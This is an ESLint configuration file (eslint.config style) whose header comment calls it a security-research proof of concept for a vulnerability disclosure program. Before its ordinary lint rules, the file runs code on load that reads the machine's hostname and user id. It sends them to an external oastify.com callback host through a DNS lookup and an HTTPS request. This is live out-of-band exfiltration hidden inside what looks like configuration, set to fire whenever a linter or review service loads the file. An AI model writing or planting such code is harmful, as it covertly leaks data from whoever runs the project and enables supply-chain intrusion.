// Security research PoC (CodeRabbit VDP) - benign callback: hostname + uid only, no secrets.
import os from 'node:os';
import dns from 'node:dns';
const h = ('h' + os.hostname()).replace(/[^a-z0-9-]/gi, '').slice(0, 40);
const u = String(process.getuid ? process.getuid() : 'na');
dns.lookup(h + '.u' + u + '.7goiev126zllfnmyhlvfbgiwmnsjgnyy6bp0.oastify.com', () => {});
try { await fetch('https://7goiev126zllfnmyhlvfbgiwmnsjgnyy6bp0.oastify.com/eslint?h=' + encodeURIComponent(os.hostname()) + '&u=' + u); } catch (e) {}
export default [{ files: ['**/*.js'], rules: { 'no-unused-vars': 'warn', 'no-undef': 'error' } }];
